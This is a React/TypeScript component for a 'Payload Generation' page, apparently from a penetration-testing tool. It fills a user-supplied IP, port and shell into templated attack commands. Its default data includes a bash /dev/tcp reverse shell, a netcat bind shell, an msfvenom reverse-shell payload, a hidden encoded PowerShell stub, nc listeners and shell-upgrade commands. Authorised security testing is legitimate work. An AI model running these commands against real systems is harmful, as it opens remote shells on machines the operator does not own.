import React, { useState, useEffect } from 'react';
import { Button } from "@/components/ui/button";
import { Tabs, TabsList, TabsTrigger, TabsContent } from "@/components/ui/tabs";
import { Select, SelectTrigger, SelectValue, SelectContent, SelectItem } from "@/components/ui/select";
import { Input } from "@/components/ui/input";
import { Card, CardContent } from "@/components/ui/card";
import { ScrollArea } from "@/components/ui/scroll-area";
// import reverseShellData from './reverse-shell-json.json';
import ScrollToTop from '../common/ScrollToTop';


// Define TypeScript interfaces
interface Command {
  name: string;
  command: string;
  meta: string[];
}

interface ShellData {
  commandTypes: {
    ReverseShell: string;
    BindShell: string;
    MSFVenom: string;
    HoaxShell: string;
  };
  reverseShellCommands: Command[];
  bindShellCommands: Command[];
  msfvenomCommands: Command[];
  hoaxShellCommands: Command[];
  shells: string[];
  listenerCommands: string[][];
  upgrade: string[];
  specialCommands: {
    [key: string]: string;
  };
  metadata: {
    version: string;
    created: string;
    author: string;
    description: string;
  };
}

const PayloadGeneration: React.FC = () => {
  const [shellData, setShellData] = useState<ShellData | null>(null);
  const [ipAddress, setIpAddress] = useState('192.168.1.1');
  const [port, setPort] = useState('4444');
  const [shell, setShell] = useState('bash');
  const [loading, setLoading] = useState(true);
  const [activeTab, setActiveTab] = useState('ReverseShell');

  // Load shell data from JSON file
  // useEffect(() => {
  //   try {
  //     const data = reverseShellData as ShellData;
  //     setShellData(data);
  //     setLoading(false);
  //   } catch (error) {
  //     console.error('Failed to load shell data:', error);
  //     setLoading(false);
  //   }
  // }, []);


  // import reverse-shell JSON remains commented
  useEffect(() => {
    const defaultData: ShellData = {
      commandTypes: {
        ReverseShell: 'Reverse Shell',
        BindShell: 'Bind Shell',
        MSFVenom: 'MSFVenom',
        HoaxShell: 'HoaxShell'
      },
      reverseShellCommands: [
        { name: 'Bash TCP', command: 'bash -i >& /dev/tcp/{ip}/{port} 0>&1', meta: ['bash', 'tcp'] }
      ],
      bindShellCommands: [
        { name: 'Netcat Bind', command: 'nc -lvnp {port} -e {shell}', meta: ['netcat', 'bind'] }
      ],
      msfvenomCommands: [
        { name: 'Linux x64', command: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f elf > shell.elf', meta: ['linux', 'x64'] }
      ],
      hoaxShellCommands: [
        { name: 'PowerShell', command: 'powershell -NoP -W Hidden -Enc ...', meta: ['windows', 'powershell'] }
      ],
      shells: ['bash', 'sh', 'powershell'],
      listenerCommands: [['nc -lvnp {port}'], ['rlwrap nc -lvnp {port}']],
      upgrade: ['python -c \'import pty; pty.spawn("{shell}")\'', 'export TERM=xterm-256color'],
      specialCommands: { tty: 'stty raw -echo; fg' },
      metadata: { version: '1.0.0', created: '2025-11-10', author: 'RTF', description: 'Default in-app payload data (fallback)' }
    };
    setShellData(defaultData);
    setLoading(false);
  }, []);




  // Get commands based on active tab
  const getCommandsForTab = () => {
    if (!shellData) return [];

    switch (activeTab) {
      case 'ReverseShell':
        return shellData.reverseShellCommands;
      case 'BindShell':
        return shellData.bindShellCommands;
      case 'MSFVenom':
        return shellData.msfvenomCommands;
      case 'HoaxShell':
        return shellData.hoaxShellCommands;
      default:
        return [];
    }
  };

  // Format the command with current settings
  const formatCommand = (command: string) => {
    return command
      .replace(/{ip}/g, ipAddress)
      .replace(/{port}/g, port)
      .replace(/{shell}/g, shell);
  };

  return (
    <div id="paylaod-generation" className="flex h-screen bg-white text-slate-900">
      <ScrollToTop targetId="paylaod-generation" />
      {/* Main Content */}
      <div className="flex-1 flex flex-col overflow-hidden">
        {/* Header */}
        <header className="h-16 border-b border-slate-200 flex items-center justify-between px-6">
          <h1 className="text-xl font-semibold">Payload Generation</h1>
          <div className="flex items-center space-x-2">
            <Button variant="outline" className="flex items-center !rounded-button whitespace-nowrap">
              <i className="fas fa-download mr-2"></i>
              Export
            </Button>
            <Button className="flex items-center !rounded-button whitespace-nowrap">
              <i className="fas fa-plus mr-2"></i>
              New Payload
            </Button>
          </div>
        </header>

        {/* Content */}
        <div className="flex-1 overflow-auto p-6">
          {/* System Settings */}
          <Card className="mb-6">
            <CardContent className="p-6">
              <h2 className="text-lg font-medium mb-4">System Settings</h2>
              <div className="grid grid-cols-3 gap-6">
                <div>
                  <label className="block text-sm font-medium mb-2">IP Address</label>
                  <Input
                    value={ipAddress}
                    onChange={(e) => setIpAddress(e.target.value)}
                    className="w-full"
                  />
                </div>
                <div>
                  <label className="block text-sm font-medium mb-2">Port</label>
                  <Input
                    value={port}
                    onChange={(e) => setPort(e.target.value)}
                    className="w-full"
                  />
                </div>
                <div>
                  <label className="block text-sm font-medium mb-2">Shell</label>
                  <Select value={shell} onValueChange={setShell}>
                    <SelectTrigger>
                      <SelectValue placeholder="Select shell" />
                    </SelectTrigger>
                    <SelectContent>
                      {shellData?.shells.map((s) => (
                        <SelectItem key={s} value={s}>{s}</SelectItem>
                      ))}
                    </SelectContent>
                  </Select>
                </div>
              </div>
            </CardContent>
          </Card>

          {loading ? (
            <div className="flex items-center justify-center h-64">
              <div className="text-slate-500">Loading shell data...</div>
            </div>
          ) : (
            <Card>
              <CardContent className="p-6">
                <Tabs value={activeTab} onValueChange={setActiveTab}>
                  <TabsList className="mb-4">
                    {shellData && Object.entries(shellData.commandTypes).map(([key, value]) => (
                      <TabsTrigger key={key} value={key}>
                        {value}
                      </TabsTrigger>
                    ))}
                  </TabsList>

                  {shellData && Object.keys(shellData.commandTypes).map((type) => (
                    <TabsContent key={type} value={type}>
                      <ScrollArea className="h-[600px]">
                        <div className="space-y-4">
                          {getCommandsForTab().map((cmd, index) => (
                            <div key={index} className="p-4 border rounded-lg">
                              <h3 className="font-medium text-slate-800">{cmd.name}</h3>
                              <div className="mt-2">
                                <p className="text-sm text-slate-600">Command:</p>
                                <code className="block mt-1 p-2 bg-slate-100 rounded text-sm font-mono">
                                  {formatCommand(cmd.command)}
                                </code>
                              </div>
                              <div className="mt-2">
                                <p className="text-sm text-slate-600">Meta:</p>
                                <div className="flex flex-wrap gap-2 mt-1">
                                  {cmd.meta.map((tag, tagIndex) => (
                                    <span key={tagIndex} className="px-2 py-1 bg-slate-100 rounded text-xs">
                                      {tag}
                                    </span>
                                  ))}
                                </div>
                              </div>
                            </div>
                          ))}
                        </div>
                      </ScrollArea>
                    </TabsContent>
                  ))}
                </Tabs>
              </CardContent>
            </Card>
          )}
        </div>
      </div>
    </div>
  );
};

export default PayloadGeneration;